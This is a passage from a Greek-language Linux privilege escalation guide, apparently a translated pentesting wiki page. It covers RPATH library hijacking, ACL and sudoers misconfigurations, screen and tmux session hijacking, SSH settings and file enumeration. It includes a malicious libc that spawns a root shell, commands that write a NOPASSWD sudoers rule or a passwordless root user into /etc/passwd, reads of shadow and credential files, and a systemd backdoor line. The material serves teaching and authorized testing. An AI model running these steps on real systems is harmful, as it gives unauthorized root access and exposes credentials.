Αυτό σημαίνει ότι θα διαβαστούν τα αρχεία ρυθμίσεων από το `/etc/ld.so.conf.d/*.conf`. Αυτά τα αρχεία ρυθμίσεων **παραπέμπουν σε άλλους φακέλους** στους οποίους θα **αναζητηθούν** οι **βιβλιοθήκες**. Για παράδειγμα, το περιεχόμενο του `/etc/ld.so.conf.d/libc.conf` είναι `/usr/local/lib`. **Αυτό σημαίνει ότι το σύστημα θα αναζητήσει βιβλιοθήκες μέσα στο `/usr/local/lib`**.

Αν, για κάποιον λόγο, **ένας χρήστης έχει δικαιώματα εγγραφής** σε οποιαδήποτε από τις διαδρομές που αναφέρονται —στο `/etc/ld.so.conf`, στον κατάλογο `/etc/ld.so.conf.d/`, σε οποιοδήποτε αρχείο μέσα στο `/etc/ld.so.conf.d/` ή σε οποιονδήποτε φάκελο ορίζεται σε αρχείο ρυθμίσεων μέσα στο `/etc/ld.so.conf.d/*.conf`— ενδέχεται να μπορέσει να αποκτήσει αυξημένα δικαιώματα.\
Δείτε **πώς μπορείτε να εκμεταλλευτείτε αυτή την εσφαλμένη ρύθμιση** στην ακόλουθη σελίδα:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Αν αντιγράψετε τη βιβλιοθήκη στο `/var/tmp/flag15/`, το πρόγραμμα θα τη χρησιμοποιήσει από αυτήν τη θέση, όπως ορίζεται στη μεταβλητή `RPATH`.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Στη συνέχεια, δημιουργήστε μια κακόβουλη βιβλιοθήκη στο `/var/tmp` με την εντολή `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="δυνατότητες"></span>Capabilities

Τα Linux capabilities παρέχουν σε μια διεργασία ένα **υποσύνολο των διαθέσιμων προνομίων του root**. Αυτό ουσιαστικά διασπά τα **προνόμια του root σε μικρότερες και διακριτές μονάδες**. Καθεμία από αυτές τις μονάδες μπορεί στη συνέχεια να εκχωρηθεί ανεξάρτητα σε διεργασίες. Έτσι, περιορίζεται το πλήρες σύνολο των προνομίων και μειώνονται οι κίνδυνοι εκμετάλλευσης.\
Διαβάστε την ακόλουθη σελίδα για να **μάθετε περισσότερα για τα capabilities και πώς να τα εκμεταλλεύεστε**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Δικαιώματα καταλόγων

Σε έναν κατάλογο, το **bit «εκτέλεσης»** σημαίνει ότι ο χρήστης στον οποίο εφαρμόζεται μπορεί να κάνει "**cd**" στον φάκελο.\
Το bit **«ανάγνωσης»** σημαίνει ότι ο χρήστης μπορεί να **παραθέτει** τα **αρχεία**, ενώ το bit **«εγγραφής»** σημαίνει ότι μπορεί να **διαγράφει** και να **δημιουργεί** νέα **αρχεία**.

## ACLs

Οι Λίστες Ελέγχου Πρόσβασης (ACLs) αποτελούν το δευτερεύον επίπεδο δικαιωμάτων διακριτικής ευχέρειας, με δυνατότητα **παράκαμψης των παραδοσιακών δικαιωμάτων ugo/rwx**. Αυτά τα δικαιώματα ενισχύουν τον έλεγχο της πρόσβασης σε αρχεία ή καταλόγους, επιτρέποντας ή αρνούμενα δικαιώματα σε συγκεκριμένους χρήστες που δεν είναι οι ιδιοκτήτες ούτε μέλη της ομάδας. Αυτό το επίπεδο **λεπτομέρειας εξασφαλίζει ακριβέστερη διαχείριση της πρόσβασης**. Περισσότερες λεπτομέρειες μπορείτε να βρείτε [**εδώ**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Δώστε** στον χρήστη "kali" δικαιώματα ανάγνωσης και εγγραφής σε ένα αρχείο:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Λάβετε** αρχεία με συγκεκριμένα ACL από το σύστημα:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="κρυφό-acl-backdoor-σε-drop-in-αρχεία-sudoers"></span><span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Κρυφή κερκόπορτα ACL σε αρχεία drop-in του sudoers

Μια συνηθισμένη λανθασμένη ρύθμιση είναι ένα αρχείο στο `/etc/sudoers.d/` που ανήκει στον root και έχει δικαιώματα `440`, αλλά εξακολουθεί να παρέχει πρόσβαση εγγραφής σε χρήστη με χαμηλά προνόμια μέσω ACL.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Αν δείτε κάτι όπως `user:alice:rw-`, ο χρήστης μπορεί να προσθέσει έναν κανόνα sudo παρά τα περιοριστικά bits δικαιωμάτων:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Αυτή είναι μια διαδρομή διατήρησης πρόσβασης/κλιμάκωσης προνομίων μέσω ACL με σημαντικό αντίκτυπο, επειδή είναι εύκολο να παραβλεφθεί σε ελέγχους που βασίζονται μόνο στο `ls -l`.

## <span class="translation-source-anchor" id="ανοιχτές-shell-sessions"></span><span class="translation-source-anchor" id="open-shell-sessions"></span>Ανοιχτές συνεδρίες shell

Η πρόσβαση σε GNU Screen μεταξύ χρηστών εξαρτάται από τη **διαμόρφωση και το ACL της εκτελούμενης συνεδρίας**, όχι μόνο από την έκδοσή του. [Η τεκμηρίωση του GNU Screen αναφέρει](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) ότι πρέπει να έχει μεταγλωττιστεί με υποστήριξη πολλών χρηστών· το `multiuser on` και μια παραχώρηση μέσω `acladd` ή κατάλληλου `aclchg` επιτρέπουν σε άλλον χρήστη να συνδεθεί στη συνεδρία. [Το εγχειρίδιο απαιτεί επίσης setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) για τον εντοπισμό συνεδριών άλλου χρήστη. Η ύπαρξη ορατού socket που ανήκει στον root ή ενός εκτελέσιμου `screen` με SUID δεν σημαίνει από μόνη της ότι μπορεί κανείς να συνδεθεί σε root shell. Επιβεβαιώστε ότι η ενεργή συνεδρία είναι πολλών χρηστών, ότι ο τρέχων χρήστης έχει ουσιαστικά δικαιώματα εισόδου/εντολών και ότι το shell της συνεδρίας εκτελείται με τα προνόμια του κατόχου της, προτού το θεωρήσετε μέσο κλιμάκωσης προνομίων.

### <span class="translation-source-anchor" id="hijacking-των-screen-sessions"></span><span class="translation-source-anchor" id="screen-sessions-hijacking"></span>Κατάληψη συνεδριών screen

**Εμφάνιση συνεδριών screen**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![Υφαρπαγή συνεδριών screen - Θέσεις των sockets (ορισμένα συστήματα εμφανίζουν τη μία ως symlink της άλλης): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Σύνδεση σε μια συνεδρία**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="παραβίαση-συνεδριών-tmux"></span><span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>Υφαρπαγή συνεδριών tmux

Αυτό ήταν πρόβλημα σε **παλιές εκδόσεις του tmux**. Δεν κατάφερα να υφαρπάξω, ως μη προνομιούχος χρήστης, μια συνεδρία tmux (v2.1) που είχε δημιουργηθεί από τον root.

**Λίστα συνεδριών tmux**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Τοποθεσίες socket (σε ορισμένα συστήματα το ένα εμφανίζεται ως symlink του άλλου) - κατάληψη συνεδριών tmux: tmux -S /tmp/dev sess ls Εμφανίστε τη λίστα χρησιμοποιώντας αυτό το socket· μπορείτε να ξεκινήσετε μια συνεδρία tmux σε αυτό το socket...](<../../images/image (837).png>)

**Συνδεθείτε σε μια συνεδρία**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Ελέγξτε το **Valentine box από το HTB** για ένα παράδειγμα.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Προβλέψιμο PRNG του Debian OpenSSL - CVE-2008-0166

Τα κλειδιά που δημιουργήθηκαν με επηρεαζόμενες εκδόσεις του OpenSSL από το Debian ή παράγωγές του κατά την ιστορική περίοδο της ευπάθειας ενδέχεται να έχουν προβλέψιμη τυχαιότητα· η τρέχουσα διανομή του host ή μια διορθωμένη έκδοση του OpenSSL δεν αποδεικνύει πώς δημιουργήθηκε ένα παλαιότερο κλειδί. Ελέγξτε το **συγκεκριμένο κλειδί** σε κατάλληλη ιστορική blacklist και εξετάστε την προέλευσή του. Το [εγχειρίδιο `ssh-vulnkey` του Debian](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) περιγράφει τον έλεγχο δημόσιων κλειδιών και του `authorized_keys`, ενώ το [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) καταγράφει τη διόρθωση του OpenSSL. Μια καταχώριση στο `authorized_keys` ενός προνομιούχου λογαριασμού αποτελεί πιθανή οδό κλιμάκωσης μόνο αν το αντίστοιχο ιδιωτικό κλειδί μπορεί να ανακτηθεί και η ισχύουσα πολιτική SSH εξακολουθεί να δέχεται αυτό το κλειδί για τον συγκεκριμένο λογαριασμό· ένα αδύναμο κλειδί **host** δεν αποτελεί από μόνο του διαπιστευτήριο σύνδεσης. Αντικαταστήστε τα παραβιασμένα κλειδιά και αφαιρέστε τις παλιές εξουσιοδοτήσεις τους.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Ενδιαφέρουσες τιμές ρυθμίσεων SSH

- **PasswordAuthentication:** Καθορίζει αν επιτρέπεται ο έλεγχος ταυτότητας με κωδικό πρόσβασης. Η προεπιλογή του upstream OpenSSH είναι `yes`· οι ρυθμίσεις της διανομής μπορούν να την παρακάμψουν.
- **PubkeyAuthentication:** Καθορίζει αν επιτρέπεται ο έλεγχος ταυτότητας με δημόσιο κλειδί. Η προεπιλογή είναι `yes`.
- **PermitEmptyPasswords**: Όταν επιτρέπεται ο έλεγχος ταυτότητας με κωδικό πρόσβασης, καθορίζει αν ο server επιτρέπει τη σύνδεση σε λογαριασμούς με κενές συμβολοσειρές κωδικού πρόσβασης. Η προεπιλογή είναι `no`.

### <span class="translation-source-anchor" id="αρχεία-ελέγχου-login"></span><span class="translation-source-anchor" id="login-control-files"></span>Αρχεία ελέγχου σύνδεσης

Αυτά τα αρχεία επηρεάζουν ποιος μπορεί να συνδεθεί και με ποιον τρόπο:

- **`/etc/nologin`**: αν υπάρχει, αποκλείει τις συνδέσεις χρηστών εκτός του root και εμφανίζει το μήνυμά του.
- **`/etc/securetty`**: περιορίζει τα σημεία από τα οποία μπορεί να συνδεθεί ο root (λίστα επιτρεπόμενων TTY).
- **`/etc/motd`**: μήνυμα που εμφανίζεται μετά τη σύνδεση (μπορεί να αποκαλύψει λεπτομέρειες για το περιβάλλον ή τη συντήρηση).

### PermitRootLogin

Καθορίζει αν ο root μπορεί να συνδεθεί μέσω SSH. Η προεπιλογή του upstream OpenSSH είναι `prohibit-password`· οι ρυθμίσεις της διανομής μπορούν να την παρακάμψουν. Πιθανές τιμές:

- `yes`: ο root μπορεί να συνδεθεί με κωδικό πρόσβασης και ιδιωτικό κλειδί
- `without-password` ή `prohibit-password`: ο root μπορεί να συνδεθεί μόνο με ιδιωτικό κλειδί
- `forced-commands-only`: ο root μπορεί να συνδεθεί μόνο με ιδιωτικό κλειδί και εφόσον έχουν οριστεί οι επιλογές εντολών
- `no` : όχι

### <span class="translation-source-anchor" id="έμπιστες-αρχές-έκδοσης-πιστοποιητικών-χρηστών-ssh"></span><span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Έμπιστες αρχές πιστοποίησης χρηστών SSH

Το `TrustedUserCAKeys` ορίζει τα δημόσια κλειδιά που εμπιστεύεται το sshd για την υπογραφή πιστοποιητικών **χρήστη**. Αν το αντίστοιχο ιδιωτικό κλειδί CA είναι αναγνώσιμο από χρήστη με λιγότερα προνόμια, εξετάστε ποιος μπορεί να αποκτήσει πιστοποιητικό και για ποιους λογαριασμούς θα μπορούσε να χρησιμοποιηθεί για έλεγχο ταυτότητας μέσω των principals του. Τα `AuthorizedPrincipalsFile` ή `AuthorizedPrincipalsCommand` μπορούν να περιορίσουν τα αποδεκτά ονόματα· όταν δεν έχει ρυθμιστεί κανένα από τα δύο, το πιστοποιητικό πρέπει να περιέχει το όνομα του λογαριασμού-στόχου. Το `PermitRootLogin prohibit-password` αποκλείει τον έλεγχο ταυτότητας του root με κωδικό πρόσβασης, αλλά μπορεί να εξακολουθεί να επιτρέπει τον έλεγχο ταυτότητας με πιστοποιητικό. Μια εκτεθειμένη διαδρομή κλειδιού από μόνη της δεν αποδεικνύει πρόσβαση: επιβεβαιώστε το ζεύγος δημόσιου/ιδιωτικού κλειδιού, τους ισχύοντες κανόνες `Match`, την πολιτική του λογαριασμού, τη συνθηματική φράση του κλειδιού, την ανάκληση και τους αποδεκτούς αλγόριθμους υπογραφής. Μην περιλαμβάνετε τα bytes του ιδιωτικού κλειδιού στην έξοδο της απαρίθμησης. Δείτε το [εγχειρίδιο ρυθμίσεων του OpenSSH server](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Ένα ιδιωτικό κλειδί CA μπορεί επίσης να χρησιμοποιηθεί **χωρίς να είναι αναγνώσιμο** από τον τρέχοντα χρήστη, αν ένας κανόνας εκχώρησης προνομίων επιτρέπει στον χρήστη αυτόν να εκτελέσει μια μη περιορισμένη [εντολή υπογραφής πιστοποιητικών όπως η `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) με την ταυτότητα του κατόχου του κλειδιού. Συσχετίστε την ακριβή επιτρεπόμενη εντολή και τα ορίσματά της με την πρόσβαση του λογαριασμού υπογραφής στο κλειδί, τη δημόσια CA που εμπιστεύονται οι ισχύουσες ρυθμίσεις του sshd, το principal που γίνεται δεκτό για τον λογαριασμό-στόχο, την περίοδο ισχύος του πιστοποιητικού και την πολιτική σύνδεσης αυτού του λογαριασμού. Μια εκχωρημένη εντολή υπογραφής ή ένα αρχείο έμπιστης CA από μόνο του δεν αποδεικνύει πρόσβαση σε άλλον λογαριασμό· μην υπογράφετε δοκιμαστικό πιστοποιητικό κατά την παθητική απαρίθμηση.

Για τη χωριστή διαδρομή εμπιστοσύνης CA ανά λογαριασμό, δείτε τη [σύγχυση οριοθετών principal πιστοποιητικών SSH](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### AuthorizedKeysFile

Καθορίζει τα αρχεία που περιέχουν τα δημόσια κλειδιά τα οποία μπορούν να χρησιμοποιηθούν για τον έλεγχο ταυτότητας χρηστών. Μπορεί να περιέχει tokens όπως το `%h`, το οποίο αντικαθίσταται από τον προσωπικό κατάλογο του χρήστη. **Μπορείτε να ορίσετε απόλυτες διαδρομές** (που αρχίζουν από `/`) ή **σχετικές διαδρομές από τον προσωπικό κατάλογο του χρήστη**. Για παράδειγμα:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Αυτή η ρύθμιση υποδεικνύει ότι, αν προσπαθήσετε να συνδεθείτε με το **ιδιωτικό** κλειδί του χρήστη «**testusername**», το ssh θα συγκρίνει το δημόσιο κλειδί του κλειδιού σας με εκείνα που βρίσκονται στα `/home/testusername/.ssh/authorized_keys` και `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

Η προώθηση του SSH agent σάς επιτρέπει να **χρησιμοποιείτε τα τοπικά σας κλειδιά SSH αντί να αφήνετε κλειδιά** (χωρίς συνθηματικές φράσεις!) στον διακομιστή σας. Έτσι, θα μπορείτε να **μεταβείτε** μέσω ssh **σε έναν host** και από εκεί να **μεταβείτε σε έναν άλλον** host **χρησιμοποιώντας** το **κλειδί** που βρίσκεται στον **αρχικό σας host**.

Πρέπει να ορίσετε αυτή την επιλογή στο `$HOME/.ssh.config` ως εξής:

```
Host example.com
  ForwardAgent yes
```

Αν το `Host` είναι `*`, κάθε φορά που ο χρήστης μεταβαίνει σε διαφορετικό μηχάνημα, εκείνο το μηχάνημα θα μπορεί να αποκτήσει πρόσβαση στα κλειδιά (κάτι που αποτελεί ζήτημα ασφάλειας).

Το αρχείο `/etc/ssh_config` μπορεί να **παρακάμψει** αυτές τις **επιλογές** και να επιτρέψει ή να απαγορεύσει αυτήν τη ρύθμιση.\
Το αρχείο `/etc/sshd_config` μπορεί να **επιτρέψει** ή να **απαγορεύσει** το ssh-agent forwarding με τη λέξη-κλειδί `AllowAgentForwarding` (από προεπιλογή επιτρέπεται).

Αν διαπιστώσετε ότι το Forward Agent είναι ρυθμισμένο σε ένα περιβάλλον, διαβάστε την ακόλουθη σελίδα, καθώς **ενδέχεται να μπορείτε να το εκμεταλλευτείτε για να κλιμακώσετε τα προνόμιά σας**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Ενδιαφέροντα αρχεία

### <span class="translation-source-anchor" id="profiles-files"></span>Αρχεία προφίλ

Το αρχείο `/etc/profile` και τα αρχεία στον κατάλογο `/etc/profile.d/` είναι **scripts που εκτελούνται όταν ένας χρήστης ανοίγει ένα νέο shell**. Επομένως, αν μπορείτε να **γράψετε ή να τροποποιήσετε οποιοδήποτε από αυτά, μπορείτε να κλιμακώσετε τα προνόμιά σας**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Αν βρείτε κάποιο ασυνήθιστο script προφίλ, θα πρέπει να το ελέγξετε για **ευαίσθητα στοιχεία**.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Αρχεία Passwd/Shadow

Ανάλογα με το λειτουργικό σύστημα, τα αρχεία `/etc/passwd` και `/etc/shadow` μπορεί να έχουν διαφορετικό όνομα ή να υπάρχει κάποιο αντίγραφο ασφαλείας. Επομένως, συνιστάται να **βρείτε όλα αυτά τα αρχεία** και να **ελέγξετε αν μπορείτε να τα διαβάσετε**, ώστε να διαπιστώσετε **αν περιέχουν hashes**:

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Σε ορισμένες περιπτώσεις, μπορείτε να βρείτε **hashes κωδικών πρόσβασης** μέσα στο αρχείο `/etc/passwd` (ή στο αντίστοιχό του).

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="εγγράψιμο-etcpasswd"></span><span class="translation-source-anchor" id="writable-etcpasswd"></span>Δυνατότητα εγγραφής στο /etc/passwd

Αρχικά, δημιουργήστε έναν κωδικό πρόσβασης με μία από τις ακόλουθες εντολές.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Στη συνέχεια, προσθέστε τον χρήστη `hacker` και τον κωδικό πρόσβασης που δημιουργήθηκε.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Π.χ.: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Τώρα μπορείτε να χρησιμοποιήσετε την εντολή `su` με τα διαπιστευτήρια `hacker:hacker`

Εναλλακτικά, μπορείτε να χρησιμοποιήσετε τις ακόλουθες γραμμές για να προσθέσετε έναν εικονικό χρήστη χωρίς κωδικό πρόσβασης.\
ΠΡΟΕΙΔΟΠΟΙΗΣΗ: ενδέχεται να μειώσετε την τρέχουσα ασφάλεια του μηχανήματος.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

ΣΗΜΕΙΩΣΗ: Στις πλατφόρμες BSD, το `/etc/passwd` βρίσκεται στα `/etc/pwd.db` και `/etc/master.passwd`, ενώ το `/etc/shadow` έχει μετονομαστεί σε `/etc/spwd.db`.

Θα πρέπει να ελέγξετε αν μπορείτε να **γράψετε σε ορισμένα ευαίσθητα αρχεία**. Για παράδειγμα, μπορείτε να γράψετε σε κάποιο **αρχείο διαμόρφωσης υπηρεσίας**;

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Για παράδειγμα, αν το μηχάνημα εκτελεί έναν διακομιστή **tomcat** και μπορείτε να **τροποποιήσετε το αρχείο ρυθμίσεων της υπηρεσίας Tomcat μέσα στο /etc/systemd/,** τότε μπορείτε να τροποποιήσετε τις γραμμές:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Το backdoor σας θα εκτελεστεί την επόμενη φορά που θα ξεκινήσει το tomcat.

### <span class="translation-source-anchor" id="έλεγχος-φακέλων"></span><span class="translation-source-anchor" id="check-folders"></span>Ελέγξτε τους φακέλους

Οι ακόλουθοι φάκελοι μπορεί να περιέχουν αντίγραφα ασφαλείας ή ενδιαφέρουσες πληροφορίες: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Πιθανότατα δεν θα μπορείτε να διαβάσετε τον τελευταίο, αλλά δοκιμάστε)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="ασυνήθιστες-τοποθεσίεςαρχεία-που-σας-ανήκουν"></span><span class="translation-source-anchor" id="weird-locationowned-files"></span>Αρχεία σε ασυνήθιστες τοποθεσίες/αρχεία που σας ανήκουν

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="αρχεία-που-τροποποιήθηκαν-τα-τελευταία-λεπτά"></span><span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Τροποποιημένα αρχεία τα τελευταία λεπτά

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="αρχεία-db-sqlite"></span><span class="translation-source-anchor" id="sqlite-db-files"></span>Αρχεία βάσεων δεδομένων Sqlite

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Για βάσεις δεδομένων εφαρμογών που είναι αναγνώσιμες, εξετάστε τα ονόματα πινάκων και στηλών για ονόματα χρηστών και hashes κωδικών πρόσβασης. Ο εντοπισμός ενός hash, η ανάκτηση του κωδικού πρόσβασης που αντιστοιχεί σε αυτό και η απόδειξη ότι ο κωδικός επαναχρησιμοποιείται σε τοπικό λογαριασμό είναι ξεχωριστά βήματα· μια γενική δεκαεξαδική συμβολοσειρά 32 χαρακτήρων δεν αρκεί για να συμπεράνετε ότι πρόκειται για MD5 ή ότι παρέχει πρόσβαση σε λογαριασμό.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>Αρχεία \*\_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Αν ένα αναγνώσιμο ιστορικό κελύφους περιέχει μια εντολή `sudo` που ακολουθείται από μια σύντομη γραμμή που μοιάζει με κωδικό πρόσβασης, εξετάστε χειροκίνητα τις γύρω γραμμές. Ένας κωδικός πρόσβασης που εισάγεται στην κανονική προτροπή του `sudo` δεν αποθηκεύεται στο ιστορικό κελύφους· η επόμενη γραμμή αποτελεί μόνο πιθανή ακούσια εισαγωγή στο κέλυφος, όχι απόδειξη ότι ο κωδικός πρόσβασης είναι έγκυρος. Το αρχείο-δείκτης `.sudo_as_admin_successful` καταγράφει προηγούμενη χρήση, όχι τρέχουσα εξουσιοδότηση.

### <span class="translation-source-anchor" id="hidden-files"></span>Κρυφά αρχεία

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptsεκτελέσιμα-στο-path"></span><span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Σενάρια/εκτελέσιμα στο PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="αρχεία-web"></span><span class="translation-source-anchor" id="web-files"></span>**Αρχεία ιστού**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Αντίγραφα ασφαλείας**

Ελέγξτε τα αναγνώσιμα αρχεία μέσα σε καταλόγους αντιγράφων ασφαλείας, καθώς και τα αρχεία των οποίων τα **ονόματα** περιέχουν `backup`: ένα αρχείο αρχειοθέτησης με αδιαφανές όνομα ή κρυπτογραφημένη επέκταση μπορεί παρ’ όλα αυτά να αποκαλύπτει παλιά δεδομένα εφαρμογής. Ένα κρυπτογραφημένο αρχείο αρχειοθέτησης είναι μόνο πιθανή πηγή έκθεσης δεδομένων. Η ανάκτηση του κωδικού πρόσβασης, η εξέταση των περιεχομένων του, η ανάκτηση ενός hash εφαρμογής και η επαναχρησιμοποίηση αυτού του κωδικού πρόσβασης για έναν λογαριασμό Unix είναι ξεχωριστά βήματα που πρέπει να επαληθευτούν· η ύπαρξη ενός hash σε ένα αρχείο αρχειοθέτησης δεν αποδεικνύει ότι είναι δυνατή η τοπική σύνδεση.

Τα αναγνώσιμα αντίγραφα ασφαλείας εικονικών μηχανών απαιτούν την ίδια εξέταση. Ένα αρχείο ρυθμίσεων `.vbox` του VirtualBox μπορεί να προσδιορίζει συνδεδεμένα είδωλα `.vdi` και να περιέχει μεταδεδομένα κρυπτογραφημένων κλειδιών δίσκου· [η τεκμηρίωση του VirtualBox αναφέρει ότι το κρυπτογραφημένο κλειδί δεδομένων αποθηκεύεται στις ρυθμίσεις της εικονικής μηχανής](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Τόσο το αρχείο ρυθμίσεων όσο και το είδωλο πρέπει να είναι προσβάσιμα για να είναι δυνατή η εξέταση του δίσκου offline. Ένας τόμος του guest μπορεί να έχει δικό του [επίπεδο κρυπτογράφησης LUKS](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), που απαιτεί ξεχωριστό κλειδί. Ακόμη και μετά από εξουσιοδοτημένη αποκρυπτογράφηση, παλιά 